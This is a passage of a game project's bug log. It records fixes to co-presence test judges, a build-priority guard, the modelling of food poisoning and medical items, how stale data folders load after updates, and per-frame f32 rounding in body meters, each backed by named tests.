     by Connect, was never redialled after its socket dropped".
   - `an_edit_typed_and_deleted_leaves_the_connection_reconnecting_after_a_drop`: "an edit of
     the Server field, typed and deleted, left the connection with no reconnect after its drop".
   - `an_address_typed_during_a_reconnect_waits_and_the_connection_still_reconnects`: "an
     address typed while A was reconnecting stopped A's reconnect".
   - `the_dialling_paths_ask_these_decisions` (src/gui/connections.rs) also holds lib.rs's two
     dialling paths to `dial_address` and the pump to the two socket handlers; seen red with
     lib.rs as on 347c8f77b: "the auto-connect and the backoff reconnect do not dial
     dial_address" (left: 0, right: 2).
   - B5's `typing_into_the_empty_server_field_waits_for_connect` stays green: a half-typed
     address in an empty field is still not dialled before Connect.

   Connect saves the config, and a test build's save reached the person's real config.json:
   `config::keep_saves_off_disk` keeps one test thread's saves off the disk.

   **The onboarding's server step (item 10)** hinted the official server as a literal, said
   "Default: united-humanity.us (the official community server)", and its Connect checked
   "/health" for an empty field, which fails; a new player who cleared the field and pressed
   Skip ended with no server, which is what an empty field means, after being told it had a
   default. It now keeps the Chat page's rule: the empty field suggests `OFFICIAL_SERVER`, the
   line under it says "With the field empty, Connect uses united-humanity.us, the official
   community server.", Connect checks `connect_target` of the field and the field then holds it
   (the ready step names it, the app dials it once setup is done), and an edit holds dialling as
   on the Chat page: an address typed there and skipped is not dialled once setup is done, while
   the address the step starts with, never edited, still is (chat connects by itself, as the
   first-hour audit kept it). A test build records Connect's check instead of sending it. Tests
   in src/gui/pages/main_menu.rs (`server_step_tests`), seen red with the step as on 347c8f77b:
   `the_server_steps_connect_with_an_empty_field_uses_the_official_server` ("the server step's
   Connect checked [\"/health\"] for an empty field"),
   `the_server_step_says_what_an_empty_field_means_as_the_chat_page_does` ("the step still
   calls the official server a default"), and
   `an_address_typed_on_the_server_step_and_skipped_is_not_dialled` ("an address typed on the
   server step and skipped was dialled once setup was done").

   **Still open:** clearing the field and quitting with nothing saved in between keeps the
   previous address, which comes back at the next launch: the field is written by Connect
   and by every other save of the config, not by the edit itself. The reverse holds too: a
   half-typed address that some other save writes to the config (the hold itself is not
   saved) is dialled at the next launch. A test path for `AppConfig::save` exists now
   (`keep_saves_off_disk`), so saving at the edit could be tested; whether the draft or the
   connected address belongs in the config is a choice about the no-server rule, not made here.

Checked 2026-10-05 (read-only): no member has joined the live server since 2026-10-01, so
today's rig visits left no rows in its member list.

## BUG-161: the co-presence rig's steady-speed judges fail a starved machine as a regression (FIXED next release, 2026-10-20; found 2026-10-04; split from BUG-152 2026-10-05)

**Seen (first filed under BUG-152):** v0.1459.0's first `--plots` runs of the co-presence
rig, with ten agents compiling, drew the game at 6 to 16 fps with single frames of 160 to
465 ms, and three of six orders failed the `steady_speed` and `meet_steady_speed` judges
(the remote walker extrapolated to 1.1 to 2.4 m/s against 1.4). The rerun with every
cargo, rustc and link process held at BelowNormal priority (a scratchpad loop,
deprioritize-builds.ps1) drew 16 to 24 fps and passed 88/88 in every order. The judges
cannot tell a starved machine from a regression, and a check that fails on a busy machine
teaches people to rerun it until it is green. BUG-152 fixed the cargo tests of the same
class; these judges are a rig's (scripts/lib/copresence-judge.js), and nothing changed
for them.

**The plan as filed:** the machine guard holds builds at BelowNormal priority for the
length of a capture (what the scratchpad loop did), and the steady-speed judges report the
frame rate and refuse to judge, as "contaminated" rather than FAIL, when frames run long
enough to break the interpolation the check measures. A judge test feeds a capture with
400 ms frames and expects "contaminated", not a FAIL.

**What the recordings show (2026-10-20, all 140 saved runs re-judged):** the four judged
legs that failed (three orders; one order failed both its walk at home and its meeting)
each had 6 to 11 frames over 150 ms in the leg, and EVERY frame outside the speed band came
within 0.32 s after one of them. The reruns with the builds held had none over 150 ms
(14 to 24 fps, longest 143 ms). So a single long frame is not enough to call a capture
starved (a rig's own screenshot takes 300 ms on a slow machine and the walk still passes);
what marks the machine is an off-pace frame that comes right after a stalled one.

**Fix (2026-10-20), both halves:**
- The judge (`scripts/lib/copresence-judge.js`). Every frame of the recording longer than
  `STALL_FRAME_S` is a stall, and an off-pace frame within `STALL_RECOVERY_S` after a stall
  is the drawing catching up. When EVERY off-pace frame is one of those, `steady_speed` (and
  so `meet_steady_speed`) is **CONTAMINATED**: `ok` false, `contaminated` true, and a detail
  that starts "NOT JUDGED, the machine was starved" and gives the frame rate, the longest
  frame and the number of stalls. When any off-pace frame is not one of those, it FAILS as
  before, and its detail says how many came after a stall and how many did not. A capture
  that stayed in the band PASSES however starved the machine was: CONTAMINATED only ever
  replaces a FAIL that the stalls explain.
  - The two numbers are the drawing's own (`src/net/sync.rs`): `STALL_FRAME_S` 0.15 s is
    `INTERP_DELAY_S`, how far behind the newest update every other player is drawn, so a
    frame that long means the machine (game, relay and scripted walker alike) went longer
    without the CPU than the drawing keeps in hand. `STALL_RECOVERY_S` 0.55 s is
    `MAX_EXTRAPOLATION_S` (0.25 s of walking on) plus three `BLEND_BACK_S` time constants
    (0.3 s, 95% of the gap blended out). A judge test reads all three out of sync.rs, so the
    numbers cannot drift apart.
  - `outcomeOf`, `OUTCOME_EXIT`, `checkWord` and `outcomeLine` sum the checks: pass (exit 0),
    fail (exit 2, whatever else was contaminated), or contaminated (exit 3, nothing failed).
    `scripts/verify-copresence.js` prints every co-presence and `--plots` check through them
    (a line reads `CONTAMINATED  steady_speed  NOT JUDGED, ...`, the last line
    `RESULT: CONTAMINATED  87/88 passed (game-first); NOT a pass: ...`), prints the game's
    frame rate and longest frame beside the measured speed, exits 3, and prints its own
    "What to do". `--plots` sums its orders the same way. `--dry-verdict` exits the same.
- The guard (`scripts/lib/machine-guard.js` `holdBuilds`). For the length of each recording
  the steady-speed judges read (the walk past the camera, the walk at home, the meeting),
  every cargo, rustc, link and cl running on the computer is held at BelowNormal and put back
  afterwards; what was held goes in the manifest's `builds_held` and the verdict. It only
  ever lowers, and only build processes: each pid is checked to still be a build, by the
  process list's own name, in the same PowerShell call that lowers it (a rustup proxy is
  `rustup.exe` there and is left alone). A build already at BelowNormal or Idle is never
  raised. Release puts back exactly what it lowered (matched by pid and start time, so a
  reused pid is never touched) plus the children a held build started meanwhile, which
  Windows starts at their parent's BelowNormal; a priority someone else changed meanwhile is
  left as they set it. It also runs on the process's exit, so an uncaught error or Ctrl+C
  puts the builds back (a hard `taskkill /F` of the rig cannot run any code; the builds then
  finish at BelowNormal, slower and otherwise unharmed). It kills nothing and changes no
  system setting; PowerShell gets `-NoProfile -NonInteractive` and a script carrying only
  pids, start times and priority-class names. With a made-up process list (other rig
  tests) it touches nothing unless a runner is handed in on purpose.

**Red first, recorded in the tests:** against the judge before the fix, "a capture with
400 ms frames (a starved machine) is CONTAMINATED, not FAIL" failed ("a starved capture must
read contaminated, not FAIL: per-frame speed 1.190 to 2.154 m/s ..."), and so did the real
recordings (`scripts/tests/fixtures/copresence-starved-2026-10-05.json`, the four failing
legs and the held rerun cut from the rig's own runs: "20261005-055745-plots-game-first home:
contaminated, not FAIL: per-frame speed 1.157 to 2.448 m/s ..."). The other direction is
held by "a normal capture with a genuinely wrong speed still FAILS" and "a starved capture
whose speed is wrong away from every stall still FAILS", each seen red against the fix with
the limits sabotaged (every frame a stall; a recovery window of forever). The guard's tests
were red before it existed, then went red one at a time against six sabotaged copies (no
exit hook, no look for late children, a fake list reaching the real runner, no name
re-check, inheritance through a parent lowered in the same look, no start-time check); the
first round found three of those unnoticed, and the tests were tightened until each was
caught. One test uses the real PowerShell on a rustc.exe it starts itself: it is lowered and
put back, a node process the made-up list calls cargo.exe is left alone, and a restore with
the wrong start time is refused.

**Re-judged:** `--dry-verdict` over all 140 saved runs, HEAD against the fix: exactly the
three starved orders changed, each from FAIL (exit 2) to CONTAMINATED (exit 3); the other 137
are judged identically, every other failure included. `just rig-tests`: 1,000 passed.
Not run: the rig itself (it boots the game; the fix was checked on saved runs only), so the
hold's effect on a live capture is unmeasured until the next `--plots` run with builds going.

## BUG-162: medicine cures nothing, and food poisoning kills in about 8 minutes (FIXED (merging in v0.1463.0), found 2026-10-05)

**Seen (by the sanitation guides' fixer, confirmed by reading the code):**
- The inventory's generic **Use** button discards its click (src/gui/pages/inventory.rs,
  `let _ = widgets::compact_button(ui, theme, "Use", ...)`), so a Bandage, Medkit, Advanced
  Medkit or Antibiotics does nothing when used.
- data/status_effects.csv's `dispel_type` column (food poisoning's is "medicine") is not a
  field of `StatusEffectDef` (crates/humanity-systems/src/status_effects.rs), so nothing removes an effect.
- Food Poisoning takes 3 health every 15 s for 5,400 s (`data/status_effects.csv`; the tick
  in crates/humanity-systems/src/food.rs): from full health it kills in about 8 minutes 20 seconds unless
  Well Fed (1 health a second) or the First Aid ability (35) outpaces it. Under the default
  Simplified death mode a respawn clears it.

**Why it matters:** real food poisoning is not a fast poison. It is mostly fluid loss over
hours to days; most healthy adults recover with fluids and rest, and the danger is
dehydration, worst in babies, older people and anyone already weak (the Library's When Food
or Water Makes You Sick says exactly this). Antibiotics help only some bacterial illnesses,
and the advice is not to take them for ordinary food poisoning. The game teaches the
opposite: an eight-minute death with medicine in the pack that cannot be taken.

**Fix (2026-10-05):** the illness takes WATER, and the medical items work from data.
- **The illness.** Food Poisoning is a `disease` row of `data/status_effects.csv` (course
  172,800 s, two days, the middle of the CDC's "1 to 3 days" for norovirus; no damage of its
  own; `speed:0.85` while it lasts) with a row in the new `data/medical/illnesses.ron`: it
  takes 1.5 L of water a day from Hydration on top of the usual 2.5 L (a labelled game choice
  under WHO's 2 L a day of rehydration solution for an adult with cholera), on the game clock,
  scaled by the Vitals drain slider, and passes by itself (`crates/humanity-systems/src/illness.rs`, applied in
  `crates/humanity-systems/src/food.rs`). Every `disease` effect now counts game seconds
  (`StatusEffects::tick_with`). Harm comes only through the existing dehydration drain, and a
  death while it was taking water reads "dehydration from Food Poisoning". While an illness
  takes water a drink keeps only a share of its water: oral rehydration solution all,
  plain water and other drinks 0.75, juice, the energy drink, coffee and tea 0.5 (labelled
  game choices from the CDC's guidance). New items: Oral Rehydration Salts (`ors_sachet_0`,
  medical; four in the starting kit, sold at the trading post) and Oral Rehydration Solution
  (1 L) (`ors_solution_0`, a beverage that keeps 24 hours, the WHO packet's limit), made by
  the hand recipe `mix_ors` from a sachet and a litre of drinking water (the backpack's or the
  tap's). The player is told when it starts (what it is, how long it lasts in this mode, what
  helps) and when it passes.
- **The modes.** Settings > Gameplay > Illness: Forgiving, the default, runs half the course
  and takes half the water (`forgiving` shares in the data); Realistic, the data's numbers.
  `AppConfig::illness_realistic`, published by `engine::survival_env`, hint read from the data.
- **Use.** `data/medical/treatments.ron` gives every medical item (all 18 in `data/items.csv`)
  what it restores, which effects it ends by a TAG on the effect, what it says when used, and
  what it says when it would not help (then it is kept, not used up, with what helps any
  illness the player has). Bandage 5 health, Medkit 30, Advanced Medkit 50 (labelled game
  choices), each ending `bleeding`; Antibiotics end only `bacterial` effects (Infection,
  Infected Wound, Plague), so not Food Poisoning; the Antidote ends `toxin` (Poisoned); the
  other twelve say why the game has no use for them yet (pain, venom, fractures, transfusion,
  a stopped heart, vitamins...). The Use button shows only for items with a row
  (`treatment::has_use`) and rides the new `use_item_request` channel (`crates/humanity-systems/src/treatment.rs`;
  `src/lib.rs` touched only in the inventory-action bridge beside Drink).
- **The data and the code agree.** `dispel_type`, which nothing read, is gone from the CSV;
  `StatusEffectDef` declares every column and refuses a row with an unknown one
  (`deny_unknown_fields`). `stackable`, `max_stacks` and `damage_type` are read but not acted
  on, and the CSV header says so.

Tests, each seen red on the code before the fix (main at ee2947a79, with this change's new
data but the old Food Poisoning row): in `crates/humanity-systems/src/illness_tests.rs`,
`an_untreated_healthy_adult_with_food_poisoning_is_alive_after_an_hour` (it killed),
`food_poisoning_takes_the_water_its_data_says`, `while_ill_oral_rehydration_solution_puts_back_more_than_water`,
`drinking_through_food_poisoning_keeps_a_body_from_harm`,
`the_simplified_mode_is_milder_than_realistic`,
`food_poisoning_tells_the_player_when_it_starts_and_when_it_passes`,
`use_on_each_medical_item_does_what_its_data_says`,
`antibiotics_do_not_end_food_poisoning_but_end_a_bacterial_infection` and
`every_status_effect_column_is_read`; `drying_out_from_food_poisoning_says_so_on_the_death_screen`
(red with the death line's illness removed); and
`config::play_mode_tests::the_illness_mode_survives_a_save_and_a_load` (red with the save leg
writing false). The Library's game sections were corrected to match
(When Food or Water Makes You Sick, How Your Body Works, Animal Health and Disease, First Aid
Until Help Arrives, Preventing and Spotting Infection, The Germs That Matter, Microbes Good and
Bad, Helping Your Neighbours After a Disaster).

**Left for later (not this bug):**
- Nobody in the game is a baby, old or already weak (the player has no `Age`), so the faster,
  more dangerous course for the vulnerable has no one to apply to; nor does vomiting that keeps
  a person from drinking. Both belong with a body that can be vulnerable.
- Nothing applies Bleeding, Infection, Infected Wound, Plague or Poisoned yet, so in play the
  dressings and medkits only restore health and Antibiotics and the Antidote are always kept;
  pain, fractures, venom, allergy and transfusion have no model at all.
- No effect stacks (`stackable`, `max_stacks`) and damage has no type (`damage_type`).
- Every drink restores the same 30 Hydration points whatever its volume (`DRINK_HYDRATION`,
  crates/humanity-systems/src/food.rs), so the litre of rehydration solution counts no more than a 500 mL
  bottle; at 20 points a litre it would be 20. A drink-volume fix changes the whole thirst
  economy and is its own change.

## BUG-163: a data folder older than the game loads no status effects at all, and any registry could do the same (part 1 FIXED v0.1463.0; part 2 FIXED next release, 2026-10-12; found 2026-10-05)

**Seen (the second seam review of the 2026-10-05 merges, item 2; confirmed on the operator's
machine):** BUG-162 removed the `dispel_type` column from `data/status_effects.csv` and made a
status effect row refuse a column it does not declare (`deny_unknown_fields`,
`crates/humanity-systems/src/status_effects.rs`). An installed game writes its data folder once, on its first
run (`storage::extract_data_if_needed`), and an update replaces only the exe, so the folder
keeps the files of the version that first ran. The one on the operator's machine,
`%APPDATA%\HumanityOS\data`, written on 2026-07-11, still has `dispel_type`. The shared CSV
parser skipped every refused row and returned the rest (`assets::loader::parse_csv`), and the
registry loader used the copy built into the exe only when the file was MISSING
(`engine::registries::load_data_registries`), so an installed copy reading that folder would load
NONE of the 70 status effects: no slowdown from thirst, hunger, fatigue or cold, Well Fed heals
nothing, Food Poisoning is no longer a disease, effects show their raw ids, medicines end nothing,
and Settings > Gameplay > Illness says the illness lasts "about an hour" (`illness::mode_hint`
read the same file the same way). The log held one warning per row, none naming the file.
(A copy run from the checkout, `just launch` included, reads the checkout's own `data/`:
`find_data_dir` prefers a source-tree data folder. The stale folder is what an installed copy
run from anywhere else reads.)

**Why it matters beyond this file:** every registry worked this way. Any data folder file the
code can no longer read row by row (a column removed from a strict row type, a field made
required, a value whose type changed) emptied its registry without a word a player could find,
and a RON file that no longer parsed left its registry out of the game.

**Fix, part 1 (2026-10-05): one rule every registry loads by.**
`embedded_data::load_data_or_embedded(data_dir, rel, build)`, and `load_text_or_embedded` for a
parser that takes text:
- the data folder's file is built inside `assets::loader::refusing_rows`, where `parse_csv`
  refuses the whole file at a row it cannot read (and counts the rest) instead of skipping it.
  When it builds, it is used: a modded file still wins, whatever it changes, adds or leaves out;
- otherwise (missing, unreadable, a row refused, does not parse) the copy built into the exe is
  used, and ONE `[built-in data copy]` line names the file, the line, the row's id and column,
  and why. On a copy of the operator's folder:

      [built-in data copy] data/status_effects.csv: this version cannot read
      ...\data\status_effects.csv: 67 of its 67 rows, the first at line 21 (strength_boost):
      unknown field `dispel_type`, expected one of `id`, `name`, `type`, ...; this run uses
      the copy compiled into the exe, not the file on disk

  The rigs already refuse a run whose log has that marker (BUG-133), so a data edit this
  version cannot read now fails a rig instead of half loading in it;
- a file with no built-in copy (a modder's own file) keeps the old leniency: the rows that can
  be read, each skipped one logged.

`parse_csv` now names a skipped row by its line in the FILE (comments counted), its id and its
column, where it used to give a record number in the comment-stripped text and no file, and it
ignores a byte-order mark (older Notepad saves one) and blank lines. `environment/region_kinds.ron`
and `manufacturing.ron`, the two registries the loader reads that had no built-in copy, now have
one: the operator's folder predates both, so an installed copy ran with no environment regions
and every craft ungraded.

**Covered:** every registry `load_data_registries` loads (items, recipes and the tool rules,
quality grades, plants, region kinds, climate, status effects, skills, equipment, creatures,
abilities, travel destinations, construction blueprints, livestock and wild spawns, weather
events, trade goods, vehicle kits, the container registry with each of its five files chosen on
its own through `ContainerRegistry::types_from_csv` and its siblings, and the fluid table); the
quests, through the new `QuestRegistry::load` (each shipped quest file by the rule, then a
modder's own files beside them; before, a data folder without its quests/ loaded no quests at
all); and the other loaders that parsed a data file and fell back to nothing: the illnesses and
the Settings illness hint (`illness::hint_data`), the medical treatments, `food_system.ron` and
the item profiles (the food system and the inventory's Eat and Drink list), grow media, tower
cups and the grown-food model's plants and items, the starting kit (`world/player.ron`), the
GUI's JSON tables, the Fibonacci homestead design, the tower configs, the home outline, the Dev
page's species list, the Crafting page's recipe list (it read recipes.csv, items.csv and the
vehicle kits from the disk alone, so a data folder without recipes.csv listed no recipes while
the game could craft them) and the relay's fleet ledger prices. Humidity, garden nutrients, weeds,
harvest windows, the death rules, the cosmos catalogue (`catalog_version`) and the ship file
already fell back on a file they cannot read, and were left alone. `scripts/lib/compiled-in.js`
holds every fn of embedded_data.rs that consults the built-in table to the
disk-first-and-say-so rule, not only `read_data_or_embedded`.

**Not covered, on purpose:**
- the player's own files, which the game writes back through the editor's autosave
  (`machines/*.ron`, `homes/*.ron`, BUG-151): their loaders are unchanged, because using the
  built-in layout and then autosaving over the player's file is a decision about the player's
  state (part 2's second question). The operator's July `machines/home.ron` and
  `home_solo.ron` still parse;
- text read only for display (the Maps page's star tables, the inventory card's item details,
  which reads items.csv by column position) and `game.csv` (key and value, read by key);
- a file this version CAN read but that is out of date. That is part 2, and on a copy of the
  operator's folder it is most of what goes wrong: items.csv has 754 rows (987 today),
  recipes.csv 362 (384), plants.csv 132 (189) and none of the 9 newer columns, creatures.csv 92
  (101), equipment.csv no `clo` (nothing worn keeps the body warm), abilities.csv no `builds`,
  containers/types.csv 11 (21), `world/player.ron` no `starting_items` (a new character starts
  with an EMPTY kit), and `food_system.ron` lacks 36 nutrition profiles that today's item list
  (built in, as his folder has none) names, so 90 foods and drinks are not edible, the water
  bottle, purified water, milk and oral rehydration solution among them.

**Part 2, FIXED 2026-10-12 (next release): the data folder follows the game, and an edit is
never overwritten.** The decision (`docs/design/ship-homes-increment-6-plan.md` section 8, item
6, adopted as recommended while the operator was away): refresh a data file only when it still
equals the copy the game last wrote there; keep an edited one, and say so in Settings > Data.
Increment 6 changes the ship file, and an install that kept its old one would be refused by an
updated server as "a different ship". Built in `crates/humanity-core/src/storage/refresh.rs`
(`docs/design/data-folder-updates.md`, "Part 2, as built", has the detail and where the build
differs from the design):
- every write of a shipped file into the data folder (the first run, a refresh, "Use the game's
  copy") is recorded in `data/.shipped.json`: the version, a fingerprint of everything it ships,
  and per file the BLAKE3 hash of exactly the bytes written;
- every start (`storage::extract_data_if_needed`, already called at boot, so lib.rs is
  unchanged) compares the stamp with the exe. Same version and same data: nothing else is read.
  Otherwise each shipped file is judged: this exe's copy already (recorded); what the game last
  wrote (replaced whole, written beside it and renamed over it); absent (written); anything else
  (kept, and named). The home designs, the ship file, starts.ron and the machine layouts follow
  the same rule, so the ship an updated server expects reaches every install whose ship file
  nobody edited;
- a folder written before the stamp (the operator's, 2026-07-11) is judged by when its files
  were written: the earliest 30-second stretch holding at least half of them (and at least 10)
  is the first run, a file written then is unedited, one written before or after is kept. On a
  copy shaped like his (this exe's own files in older forms, all one second, one edited an hour
  later, one copied in with an older time, one missing) the refresh replaces all but the two and
  writes the missing one;
- never a source tree's data/ (the folder above holds Cargo.toml, or the folder it really is
  does), never a folder that is a link or has a link on the way to a shipped file (every rig's),
  and no stamp there; the first run and "Use the game's copy" refuse it too;
- a pass that cannot write a file (one open in a spreadsheet, say) leaves every file whole,
  keeps the stamp's old version so the next start finishes it, and records what it did write;
- Settings > Data > "Data folder" (`src/gui/pages/settings/data_folder.rs`) shows the version
  the folder holds, what the last update brought up to date, what it could not write, each kept
  file with "Use the game's copy" (moves yours aside as `<name>.yours-<version>`, never deletes)
  and "Show the file", and each file this run did not use because this version cannot read it,
  with why (`embedded_data::builtin_copies_this_run`, fed by `note_builtin_copy`). In-app debt
  closed: `docs/design/in-app-ops.md`, "A data folder older than the app".

Left as they are: an editor save rewrites a home, the ship or a machine layout in its own format,
so one saved without a real change counts as edited and is kept (before v0.1459.0, BUG-151,
merely opening the editor did that); things a player placed live in the save, so a home that
follows a new default can move rooms under them; and the "other ship" sentence in
`engine/home_plot.rs` still says an update does not replace the ship file (now true only for a
kept or left-alone one).

Part 2's tests, each seen red against a deliberate break (break and failure text in each doc
comment): the eight in `crates/humanity-core/src/storage/refresh_tests.rs` (a stamped folder keeps an edit and takes
the rest; a build of the same version with other data refreshes; an unstamped folder of one
moment is refreshed whole and a later edit and an older copied-in file are kept; one with no
first-run moment keeps everything; a source tree, a rig's junction, a junction to a plain folder
and a data/ with a junctioned subfolder are left byte for byte alone with no stamp; a pass with a
refused write keeps every file whole and the old version, and the next start finishes it; the
first run stamps every file; "Use the game's copy" moves the file aside), the Settings block's
`the_block_names_each_kept_file_with_its_two_buttons_and_each_file_not_used`, and
`embedded_data::tests::a_file_served_from_the_built_in_copy_is_listed_once_for_settings`.

Part 1's tests, each seen failing first:
- `engine::registries::tests::a_status_effects_file_with_an_old_column_loads_the_built_in_copy`, red on
  main at 347c8f77b: "a status_effects.csv with an old column loaded 0 status effects, not the 70
  built in"; and `a_status_effects_file_with_one_bad_row_loads_the_built_in_copy`, red on main: "a
  status_effects.csv with one bad row loaded 1 status effects, not the 70 built in". Both also hold
  that exactly one log line names the file and none is written per row, read back through the new
  test-only `test_log::capture`;
- `a_current_status_effects_file_on_disk_wins_over_the_built_in_copy`, which passes on main (mods
  already won) and was seen red with the loader made to always use the built-in copy: "a current
  status_effects.csv on disk was not used: 70 status effects loaded, not its 2";
- `the_shipped_data_folder_loads_every_registry_without_a_warning` (passes on main too; red with an
  unreadable row appended to abilities.csv: "... line 158 (junk_ability), column mana_cost: invalid
  float literal") and `every_registry_here_loads_by_the_shared_rule` (red with a registry reading the
  built-in table itself: "registries.rs loads a file with get_embedded, not load_data_or_embedded");
- `illness::tests::the_settings_hint_names_the_course_with_a_data_folder_older_than_the_game`, red
  with the hint's old read: "... Realistic: it lasts about an hour ...";
- `quests::quest_tests::a_shipped_quest_file_the_game_cannot_read_comes_from_its_built_in_copy`, red
  with `load` reading the folder alone: "the opening quest is missing when its file cannot be read";
- `gui::loaders::crafting_recipes_load_tests::a_data_folder_without_recipes_lists_the_built_in_ones`,
  red with the Crafting page's old disk-only read: "the built-in recipes are listed: 0 found";
- the rule's own unit tests in `assets::loader` and `embedded_data` (new code, nothing older to run
  them against), and three in `scripts/tests/compiled-in.test.js`, two of them red against the old
  check (no problem named load_data_or_embedded).

## BUG-164: at time speed 1 the body's needs, its health and an illness's countdown lose each frame to rounding (FIXED next release, found 2026-10-05)

**Seen (item 1 of the second seam review of 2026-10-05, confirmed by new tests):** the body's
meters are f32, and at time speed 1 a frame's share of a day's need is a few millionths of a
point: thirst takes 0.0000096 of a point a frame at 60 frames a second, hunger 0.0000028,
starving 0.0000014 of health. An f32 between 64 and 128 moves in steps of 0.0000076, so
every frame's change was rounded to a whole number of steps, or to none. An effect's time
left was an f32 too, and at two days (172,800 s) it moves in steps of 1/64 s. Through the
real FoodSystem tick, from a full stomach (`crates/humanity-systems/src/food_frame_rate_tests.rs`), on main
at 347c8f77b:
- "Forgiving at 60 frames a second, 10 game minutes: satiation fell 0.0000, its rate says
  0.0992; Hydration fell 0.2747, its rate says 0.3472; energy fell 0.8240, its rate says
  0.7813; the waste meter rose 0.2747, its rate says 0.2315; starving took health 0.0000,
  its rate says 0.0496; the illness took water (points) 0.0000, its rate says 0.1042; the
  illness's countdown ran 562.50 s while the clock ran 600.00 s"
- Realistic at 60: the same, and "the illness took water (points) 0.2747, its rate says
  0.2083" (1.32 times).
- At 144: Hydration 0.6592 against 0.3472 (1.9 times), energy 0.6592 against 0.7813, the
  waste meter and the illness's water 0; the countdown "ran 0.00 s" in Realistic and
  675.00 s in Forgiving.
- At 240: satiation, Hydration, the waste meter and the illness's water all 0, energy 1.0986
  against 0.7813; the countdown "ran 0.00 s" in Realistic, 1125.00 s in Forgiving.
- Twelve game hours and then the whole course (the ignored runs, 26 minutes in a debug
  build): at 60, satiation fell 0.0000 of 7.1429 and Hydration 19.78 of 25.00, and the
  illness "had not passed 2 minutes after its 24 h course" (Forgiving) or its 48 h course
  (Realistic); at 144, Hydration fell 41.73 of 25.00 and Forgiving's illness "passed after
  21.901 h"; at 240, Hydration fell 0.0000 of 25.00 in twelve hours and Forgiving's
  illness passed after 22.302 h; Realistic's countdown "ran 0.00 s while the clock ran
  43200.00 s" at both 144 and 240 and never ended.

**Why it matters:** since v0.1005.1 (2026-07-27), when the needs moved to real-scale clocks,
a new character (satiation 80) never got hungry at 60 frames a second; at 240 Hydration did
not fall at all above 64 points unless the body sweated; starving never took health from a
healthy body; and the waste meter stopped filling by itself above 64 at 144 frames a second
(above 32 at 240), so at those rates only meals made anyone Unsanitary.
The one clock (v0.1395.0, 3cef4709c) kept all of it at the default time speed 1, and BUG-162's
illness inherited it: no water taken in Forgiving above 64 Hydration, and a Realistic illness
that never passed on a 144 Hz display. The Library's How Your Body Works and When Food or
Water Makes You Sick quoted the right rates (Hydration empties in about two days, Satiation
in about a week, food poisoning lasts two days or one and takes 1.5 L a day or half); the
game did not deliver them at frame rate. Every long test stepped minutes per tick, where
the rounding is far below the change, which is how it went unseen (the illness tests stepped
600 s; the water tanks' BUG-096 was the same defect).

**Fix (2026-10-05): every per-frame change to the body is worked out in f64, and nothing
f32 rounding holds back is lost** (`crates/humanity-systems/src/food.rs`, the EXACT AT ANY FRAME RATE note).
- An effect's time left is an f64 (`ActiveEffect::remaining`, `crates/humanity-core/src/ecs/components.rs`);
  `StatusEffects::apply` takes any duration that converts to f64, `tick_with` takes each
  frame's step off the f64, and `StatusEffects::remaining` reads it. A save written with the
  f32 loads unchanged (test below); the HUD's effect list converts it back
  (`src/lib.rs`, one line).
- The meters stay f32 for everything else that reads them (the HUD, the save, abilities,
  combat). Each per-frame change goes through `change_exactly`, which works out the exact
  result in f64, holds it within the meter's bounds, and keeps what rounding held back in
  the body's `BodyCarry` for the next frame, the way the water tanks carry theirs
  (BUG-096). The carry is under half an f32 step and is not saved. Through it now: satiation
  (hunger), Hydration (the day's thirst, an illness's water and sweat), energy, oxygen
  (breath, both ways), the waste meter, and Health (starving, drying out, suffocation, heat
  and cold, a hard burn, and every effect's damage and healing).
- `Illnesses::water_l` works in f64 (`crates/humanity-systems/src/illness.rs`).
- Checked and left as they were, because they had no such flaw: the body heat model (its
  state is f64 since 2026-09-27; its per-frame sweat and harm are amounts, not sums, and now
  land through the carry), the spoilage clocks (f64), the urine tank (f64), the conditions'
  short timers and the real-second buffs (seconds to minutes, where an f32's step is far
  below a frame).

**Ill again while still ill (item 7 of the same review, fixed with it):** eating spoiled
food, or a raw food's chance of illness, while Food Poisoning still lasted applied it again
with `max(left, a fresh course)` and said nothing: a litre of rehydration solution drunk past
its 24 hours, two hours before the end, made it two more days, silently. Now it does not
start over. `data/medical/illnesses.ron` gives each illness `again_adds_h`, the most a
second exposure adds to the time left (game hours of the Realistic course, Forgiving's
course share of them, never past a fresh course), 0 for Food Poisoning: a labelled game
choice, because the sources the file cites give how long a bout lasts and nothing about a
second helping during it. The player is told in plain words either way: the illness's
`again` line and the time it still has to run ("You are already ill with Food Poisoning, so
this does not start it over. It still passes on its own in about 2 hours.";
`Illnesses::again`, `Illnesses::again_notice`). The two Library guides say so.

**Tests:**
- `crates/humanity-systems/src/food_frame_rate_tests.rs`, through the real FoodSystem tick at 1/60, 1/144
  and 1/240 of a game second at time speed 1, from a full stomach: six ten-minute runs that
  always run (both Illness modes at each rate: satiation, Hydration with the body heat
  model's own sweat, energy and the waste meter each within one percent of its rate, a
  starving adult's health within one percent of starvation's, the illness's water within
  one percent of its data, and its countdown within a second of the clock), and six
  whole-course runs, ignored by default for their length (a tick costs about 40
  microseconds in a debug build, so they took 26 minutes red): the same over twelve game
  hours, then the illness must pass within a minute of its course. All twelve seen red on
  main at 347c8f77b with the messages above, and all twelve pass with the fix (the
  whole-course runs in 24.5 minutes, six at once).
- `illness_tests::eating_spoiled_food_again_while_ill_does_not_start_the_illness_over`, seen
  red: "ill again two hours before the end: it had not passed 24 h later (it was due in 2
  h), and the player was told \"\"".
- `illness::tests::being_ill_again_adds_at_most_what_the_data_says` and
  `being_ill_again_is_told_in_plain_words` (the rule with an illness whose data adds six
  hours, both modes, the fresh-course cap); `save_load::body_tests::a_body_saved_with_f32_timers_still_loads`.

**Left, and since fixed:**
- `crates/humanity-systems/src/fire.rs` took a fire's damage from Health each frame in f32 (1 a second at
  full intensity). At full intensity that is hundreds of f32 steps a frame, so the error is
  under 0.1 percent; on a fire burning down to a twentieth of its intensity it nears 2
  percent. FIXED in two steps. The first-hour audit's S8 (2026-10-12,
  `a_weak_fire_takes_its_share_exactly_at_any_frame_rate`) moved the harm to f64 with a carry,
  and a body's burn to the food system. The rest on
  2026-10-20: a fire's tick is now its exact dose, the integral of its intensity over the part
  of the tick it burned (`fire::burn_step`: suppression takes the intensity down in a straight
  line, and a fire whose fuel runs out or whose intensity reaches zero mid-tick burns only to
  that moment), and its intensity and fuel take their changes through `change_exactly` with
  the fire's own carry. Its spread chance follows the dose too (1 - e^(-rate x dose)). Seen red
  on the old tick in `wounds_tests::the_same_seconds_in_a_fire_do_the_same_harm_at_30_and_240_frames_a_second`:
  a weak fire's fuel went 3.08 s in a minute at 30 frames a second and 3.52 s at 240 (17% too
  fast: the fuel's f32 step at 3,000 is larger than a frame's share), a fire put out by a
